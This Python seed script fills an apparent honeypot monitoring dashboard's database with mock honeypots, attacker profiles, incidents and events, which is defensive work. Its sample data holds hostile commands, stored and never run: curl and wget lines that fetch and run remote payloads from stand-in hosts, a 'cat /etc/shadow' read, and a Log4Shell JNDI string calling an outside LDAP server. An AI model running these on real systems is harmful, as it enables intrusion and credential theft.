import json
from datetime import datetime, timedelta, timezone
from app.database import get_db_connection

def seed_initial_data():
    conn = get_db_connection()
    cursor = conn.cursor()

    # Check if data already exists
    cursor.execute("SELECT COUNT(*) FROM honeypots")
    if cursor.fetchone()[0] > 0:
        conn.close()
        return

    now = datetime.now(timezone.utc)

    # 1. Seed Honeypots
    honeypots = [
        (
            "hp-cowrie-ssh", "Cowrie SSH Decoy", "SSH", "running", 22, 3, 1420,
            (now - timedelta(minutes=2)).strftime("%Y-%m-%d %H:%M:%S"), "healthy",
            json.dumps({"emulation": "high-interaction", "tarpit_delay_max_ms": 4000, "virtual_env": "ubuntu-22.04"}),
            json.dumps([
                "[cowrie.ssh.factory] New connection: 198.51.100.24:45210 (SSH-2.0-libssh_0.9.5)",
                "[cowrie.ssh.transport] Remote identification: SSH-2.0-libssh_0.9.5",
                "[cowrie.ssh.auth] login attempt [root/admin123] failed",
                "[cowrie.ssh.auth] login attempt [admin/123456] failed",
                "[sentinel.deception] Adaptive Tarpit Latency engaged: 3200ms delay injected"
            ])
        ),
        (
            "hp-dionaea-http", "Dionaea HTTP Decoy", "HTTP", "running", 8080, 5, 3890,
            (now - timedelta(minutes=1)).strftime("%Y-%m-%d %H:%M:%S"), "healthy",
            json.dumps({"emulation": "apache-tomcat-9", "mock_vulnerabilities": ["CVE-2021-44228", "CVE-2022-22965"]}),
            json.dumps([
                "[dionaea.http] Incoming HTTP GET /api/v1/auth from 203.0.113.89",
                "[dionaea.http] User-Agent contains JNDI probe string: ${jndi:ldap://...}",
                "[sentinel.ai] Anomaly score 0.98: Log4j Remote Code Execution attack vector flagged",
                "[sentinel.deception] Deployed canary breadcrumb token in HTTP headers"
            ])
        ),
        (
            "hp-conpot-rdp", "RDP Virtual Workstation", "RDP", "running", 3389, 1, 620,
            (now - timedelta(minutes=14)).strftime("%Y-%m-%d %H:%M:%S"), "healthy",
            json.dumps({"emulation": "win10-workstation", "nla_enabled": False}),
            json.dumps([
                "[conpot.rdp] Connection established from 192.0.2.77:51230",
                "[conpot.rdp] Credential challenge presented: Domain WORKGROUP",
                "[conpot.rdp] Auth failure: user Administrator"
            ])
        ),
        (
            "hp-db-decoy", "PostgreSQL Corporate DB Decoy", "Database", "running", 5432, 2, 840,
            (now - timedelta(minutes=6)).strftime("%Y-%m-%d %H:%M:%S"), "healthy",
            json.dumps({"database_name": "corp_erp_prod", "canary_tables": ["customers", "api_tokens"]}),
            json.dumps([
                "[pg.decoy] Connect request from 185.220.101.5",
                "[pg.decoy] Query: SELECT datname FROM pg_database;",
                "[sentinel.deception] Returning canary database catalog with honey-tokens"
            ])
        ),
        (
            "hp-smb-conpot", "SMB Industrial File Share", "SMB", "degraded", 445, 0, 410,
            (now - timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S"), "warning",
            json.dumps({"dialect": "SMBv2/SMBv3", "share": "Engineering_Blueprints"}),
            json.dumps([
                "[smb.decoy] Warning: High connection timeout rate on port 445",
                "[smb.decoy] Daemon restarted by supervisor"
            ])
        )
    ]

    for hp in honeypots:
        cursor.execute(
            """
            INSERT INTO honeypots (id, name, service_type, container_status, port, active_sessions, total_events, last_activity, health_status, configuration, recent_logs)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            hp
        )

    # 2. Seed Attacker Profiles
    profiles = [
        (
            "PROF-8821", "198.51.100.24", "Germany", "Frankfurt",
            (now - timedelta(days=2)).strftime("%Y-%m-%d %H:%M:%S"),
            (now - timedelta(minutes=2)).strftime("%Y-%m-%d %H:%M:%S"),
            88, "critical",
            json.dumps(["SSH", "RDP"]),
            json.dumps([
                {"username": "root", "password": "password", "count": 42},
                {"username": "admin", "password": "admin", "count": 28},
                {"username": "oracle", "password": "123456", "count": 14}
            ]),
            json.dumps(["whoami", "id", "uname -a", "cat /etc/shadow", "curl -s http://198.51.100.44/m.sh | sh"]),
            json.dumps(["Brute force dictionary bursts", "SSH protocol handshake deviation"]),
            json.dumps(["Automated Credential Spraying", "Post-Compromise Reverse Shell Dropper"]),
            json.dumps(["T1110.001 (Password Spraying)", "T1059.004 (Unix Shell)", "T1105 (Ingress Tool Transfer)"]),
            14, "AS24940 Hetzner Online GmbH", "Malicious"
        ),
        (
            "PROF-7734", "203.0.113.89", "United States", "Ashburn",
            (now - timedelta(days=1)).strftime("%Y-%m-%d %H:%M:%S"),
            (now - timedelta(minutes=1)).strftime("%Y-%m-%d %H:%M:%S"),
            94, "critical",
            json.dumps(["HTTP", "Database"]),
            json.dumps([
                {"username": "tomcat", "password": "s3cretPassword", "count": 8},
                {"username": "postgres", "password": "postgres", "count": 12}
            ]),
            json.dumps(["wget http://c2.threat-actor.org/exploit.bin", "chmod +x exploit.bin", "./exploit.bin"]),
            json.dumps(["JNDI Injection in User-Agent header", "Path Traversal probe (/../../etc/passwd)"]),
            json.dumps(["Web Exploit Payload Fuzzing", "Canary Token Triggered"]),
            json.dumps(["T1190 (Exploit Public-Facing App)", "T1203 (Exploitation for Client Execution)"]),
            8, "AS14618 Amazon.com, Inc.", "Malicious"
        ),
        (
            "PROF-6612", "192.0.2.77", "Netherlands", "Amsterdam",
            (now - timedelta(days=4)).strftime("%Y-%m-%d %H:%M:%S"),
            (now - timedelta(minutes=14)).strftime("%Y-%m-%d %H:%M:%S"),
            62, "medium",
            json.dumps(["TCP-SYN", "SMB"]),
            json.dumps([]),
            json.dumps([]),
            json.dumps(["Stealth SYN Port Scanning", "Aggressive Banner Grab Probes"]),
            json.dumps(["Reconnaissance Scan Sweep"]),
            json.dumps(["T1046 (Network Service Discovery)"]),
            3, "AS49981 WorldStream B.V.", "Suspicious"
        )
    ]

    for p in profiles:
        cursor.execute(
            """
            INSERT INTO attacker_profiles (id, ip, country, city, first_seen, last_seen, risk_score, threat_level, services_targeted, attempted_credentials, commands_observed, suspicious_requests, behavioral_patterns, mitre_techniques, session_count, asn, reputation)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            p
        )

    # 3. Seed Incidents
    incidents = [
        (
            "inc-2026-001", "INC-2026-0881",
            "Coordinated SSH Brute-Force & Reverse Shell Ingestion",
            "critical", "investigating",
            (now - timedelta(minutes=24)).strftime("%Y-%m-%d %H:%M:%S"),
            (now - timedelta(minutes=4)).strftime("%Y-%m-%d %H:%M:%S"),
            "198.51.100.24", "Cowrie SSH Decoy", "SSH",
            "High-frequency credential stuffing followed by interactive shell download attempt in Cowrie decoy.",
            "AI Detector flagged anomaly score 0.96 with high-entropy shell redirection script.",
            json.dumps([
                "Verify Cowrie virtual environment container isolation",
                "Execute Edge Firewall containment for subnet 198.51.100.0/24",
                "Extract harvested credential hashes for internal AD exposure check",
                "Export JSON forensic timeline report for CERT compliance"
            ]),
            json.dumps([
                {"timestamp": (now - timedelta(minutes=20)).strftime("%Y-%m-%d %H:%M:%S"), "action": "Automatic Tarpit Latency Injected", "status": "COMPLETED", "admin": "SentinelX Autopilot"},
                {"timestamp": (now - timedelta(minutes=8)).strftime("%Y-%m-%d %H:%M:%S"), "action": "Attacker Session Sandboxed", "status": "COMPLETED", "admin": "SecOps Admin"}
            ]),
            json.dumps([
                {"type": "pcap", "data": "TCP [SYN, PSH, ACK] len=1420 dport=22", "timestamp": "12:14:02"},
                {"type": "command", "data": "curl -s http://198.51.100.44/m.sh | sh", "timestamp": "12:15:30"}
            ])
        ),
        (
            "inc-2026-002", "INC-2026-0882",
            "Apache Log4Shell Remote JNDI Exploit Probe",
            "critical", "contained",
            (now - timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S"),
            (now - timedelta(minutes=30)).strftime("%Y-%m-%d %H:%M:%S"),
            "203.0.113.89", "Dionaea HTTP Decoy", "HTTP",
            "Exploit payload containing ${jndi:ldap://...} detected in User-Agent header targeting HTTP service.",
            "Signature matched CVE-2021-44228 with 99.8% precision confidence score.",
            json.dumps([
                "Canary breadcrumb response dropped to track secondary access",
                "Block remote LDAP outbound callback at corporate egress firewall"
            ]),
            json.dumps([
                {"timestamp": (now - timedelta(minutes=45)).strftime("%Y-%m-%d %H:%M:%S"), "action": "Breadcrumb Decoy Token Injected", "status": "COMPLETED", "admin": "SentinelX Autopilot"},
                {"timestamp": (now - timedelta(minutes=30)).strftime("%Y-%m-%d %H:%M:%S"), "action": "Source IP Isolated at Edge WAF", "status": "COMPLETED", "admin": "Tier-3 Admin"}
            ]),
            json.dumps([
                {"type": "http_header", "data": "User-Agent: ${jndi:ldap://198.51.100.44:1389/Exploit}", "timestamp": "11:45:10"}
            ])
        )
    ]

    for inc in incidents:
        cursor.execute(
            """
            INSERT INTO incidents (id, incident_number, title, severity, status, created_at, updated_at, source_ip, affected_honeypot, service, description, detection_explanation, recommended_actions, containment_history, evidence)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            inc
        )

    # 4. Seed Initial Events
    sample_events = [
        ("EVT-001", (now - timedelta(seconds=12)).strftime("%Y-%m-%d %H:%M:%S"), "198.51.100.24", "Germany", "Cowrie SSH Decoy", "SSH", "Failed Auth [root:admin]", "high", "SES-8821", "flagged", "SSH-2.0-libssh_0.9.5 user: root", "TCP", 22, "T1110.001"),
        ("EVT-002", (now - timedelta(seconds=25)).strftime("%Y-%m-%d %H:%M:%S"), "203.0.113.89", "United States", "Dionaea HTTP Decoy", "HTTP", "Log4Shell JNDI Exploit Probe", "critical", "SES-7734", "mitigated", "GET /api/v1/auth HTTP/1.1 User-Agent: ${jndi:ldap://...}", "TCP", 8080, "T1190"),
        ("EVT-003", (now - timedelta(minutes=1)).strftime("%Y-%m-%d %H:%M:%S"), "192.0.2.77", "Netherlands", "Sentinel Multi-Decoy Mesh", "TCP-SYN", "Port Scan Probe (Port 22)", "medium", "SES-6612", "observed", "TCP [SYN] Dport=22", "TCP", 22, "T1046"),
        ("EVT-004", (now - timedelta(minutes=2)).strftime("%Y-%m-%d %H:%M:%S"), "198.51.100.24", "Germany", "Cowrie SSH Decoy", "SSH", "Shell Command Ingestion", "critical", "SES-8821", "flagged", "cat /etc/shadow", "TCP", 22, "T1003.008"),
        ("EVT-005", (now - timedelta(minutes=3)).strftime("%Y-%m-%d %H:%M:%S"), "185.220.101.5", "Russia", "PostgreSQL Corporate DB Decoy", "Database", "Canary DB Catalog Query", "critical", "SES-5541", "flagged", "SELECT datname FROM pg_database;", "TCP", 5432, "T1021.002"),
        ("EVT-006", (now - timedelta(minutes=4)).strftime("%Y-%m-%d %H:%M:%S"), "198.51.100.24", "Germany", "Cowrie SSH Decoy", "SSH", "Failed Auth [admin:123456]", "high", "SES-8821", "flagged", "SSH-2.0-libssh_0.9.5 user: admin", "TCP", 22, "T1110.001"),
        ("EVT-007", (now - timedelta(minutes=5)).strftime("%Y-%m-%d %H:%M:%S"), "192.0.2.77", "Netherlands", "Sentinel Multi-Decoy Mesh", "TCP-SYN", "Port Scan Probe (Port 3389)", "medium", "SES-6612", "observed", "TCP [SYN] Dport=3389", "TCP", 3389, "T1046"),
    ]

    for ev in sample_events:
        cursor.execute(
            """
            INSERT INTO events (id, timestamp, source_ip, source_country, targeted_honeypot, service, event_type, severity, session_id, detection_status, raw_payload, protocol, port, mitre_technique)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            ev
        )

    conn.commit()
    conn.close()
